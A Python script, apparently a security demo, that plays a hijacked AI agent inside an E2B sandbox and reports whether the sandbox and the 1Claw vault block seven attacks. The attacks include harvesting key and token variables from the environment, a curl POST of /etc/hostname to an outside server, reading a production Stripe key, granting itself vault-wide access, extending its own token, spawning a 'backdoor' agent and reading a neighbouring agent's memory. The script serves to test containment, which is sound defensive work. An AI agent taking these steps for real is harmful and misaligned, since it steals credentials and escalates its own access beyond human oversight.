"""Play a hijacked agent inside the sandbox: try what an attacker would, and report what actually happened.

Runs inside an E2B sandbox started by e2b_oneclaw. Every attempt is a real request; nothing is assumed.
Prints one `ATTACK {...}` JSON line per attempt.

Environment: VAULT_ID, NEIGHBOUR_ID (another sandbox's 1Claw agent), PARENT_ID, ONECLAW_AGENT_ID, and optionally
ATTACK_PACE (seconds to wait after each attempt, so a demo can be followed).
"""
import json
import os
import re
import subprocess
import time

import oneclaw_sandbox as oc

ME, VAULT, NEIGHBOUR, PARENT = (os.environ.get(k, "") for k in ("ONECLAW_AGENT_ID", "VAULT_ID", "NEIGHBOUR_ID", "PARENT_ID"))
PACE = float(os.environ.get("ATTACK_PACE") or 0)
API = oc.API


def report(key, title, tried, blocked, evidence, by):
    print("ATTACK " + json.dumps({"key": key, "title": title, "tried": tried, "blocked": blocked,
                                  "evidence": evidence, "by": by}), flush=True)
    time.sleep(PACE)


def attempt(method, path, body=None):
    """Returns the HTTP status 1Claw answers with."""
    try:
        oc.request(method, f"{API}{path}", body)
        return 200
    except oc.OneClawError as e:
        return e.status


def sh(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=20, check=False).stdout.strip()


# 1. Steal the keys from the environment.
found = [k for k, v in os.environ.items() if re.search(r"KEY|TOKEN|SECRET|PASSWORD", k) and v]
report("env", "Steal API keys from the environment", "env | grep -E 'KEY|TOKEN|SECRET'", not found,
       f"{len(found)} found" if found else "nothing there", "1Claw + E2B")

# 2. Send data to a server the attacker controls.
code = sh("curl -s -m 6 -o /dev/null -w '%{http_code}' -X POST -d @/etc/hostname https://httpbin.org/post || true") or "000"
report("exfil", "Send data to an outside server", "curl -X POST https://httpbin.org/post", code == "000",
       "connection refused" if code == "000" else f"HTTP {code}", "E2B")

# 3. Read a production secret that sits in the same vault.
s = attempt("GET", f"/v1/vaults/{VAULT}/secrets/prod/stripe/api-key")
report("secret", "Read a production secret from the vault", "GET /v1/vaults/…/secrets/prod/stripe/api-key", s in (401, 403, 404),
       f"HTTP {s}", "1Claw policy")

# 4. Grant itself access to everything.
s = attempt("POST", f"/v1/vaults/{VAULT}/policies", {"secret_path_pattern": "**", "principal_type": "agent",
                                                      "principal_id": ME, "permissions": ["read", "write"]})
report("escalate", "Grant itself access to the whole vault", "POST /v1/vaults/…/policies  {path: **}", s in (401, 403), f"HTTP {s}", "1Claw")

# 5. Make itself a longer-lived token.
s = attempt("PATCH", f"/v1/agents/{ME}", {"token_ttl_seconds": 86400})
report("persist", "Extend its own token to 24 hours", "PATCH /v1/agents/me  {token_ttl: 86400}", s in (401, 403), f"HTTP {s}", "1Claw")

# 6. Create a new agent to keep a foothold after the sandbox dies.
s = attempt("POST", f"/v1/agents/{PARENT}/children", {"name": "backdoor"})
report("spawn", "Create a backdoor agent", "POST /v1/agents/…/children", s in (401, 403), f"HTTP {s}", "1Claw")

# 7. Read the memory of another sandbox's agent.
s = attempt("GET", f"/v1/agents/{NEIGHBOUR}/memory/child:{NEIGHBOUR}/review")
report("lateral", "Read a neighbouring sandbox's memory", "GET /v1/agents/<neighbour>/memory/…", s in (401, 403, 404), f"HTTP {s}", "1Claw identity")
